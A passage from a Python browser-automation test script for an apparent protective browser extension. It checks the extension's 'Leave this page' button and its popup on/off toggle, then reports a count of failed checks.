        tab.close()

        # "Leave this page" closes the tab.
        tab, warned = visit("https://setdata.kit.example/")
        closed = []
        tab.on("close", lambda _: closed.append(True))
        tab.click("#leave")
        check(settle(lambda: bool(closed)), "Leave this page closes the tab")

        # Off through the popup, as a person would turn it off.
        popup = ctx.new_page()
        popup.goto(f"chrome-extension://{ext_id}/popup/popup.html")
        check(settle(lambda: popup.is_checked("#guardToggle")), "the popup shows it on")
        popup.click("#guardToggle")
        check(settle(lambda: registered() == []), "turning it off unregisters the scripts")
        check(sw.evaluate(CATPHISH), "catphishai.com access is still there after turning it off")
        popup.close()
        tab, warned = visit("https://setdata.kit.example/", wait=3000)
        check(not warned, "no warning once it is off")
        tab.close()
        ctx.close()


def main():
    with ProcessPoolExecutor(len(SHARES)) as pool:
        failures = sum(pool.map(share, SHARES), [])
    if failures:
        sys.exit(f"{len(failures)} check(s) failed")
    print("all guard checks passed")


if __name__ == "__main__":
    main()
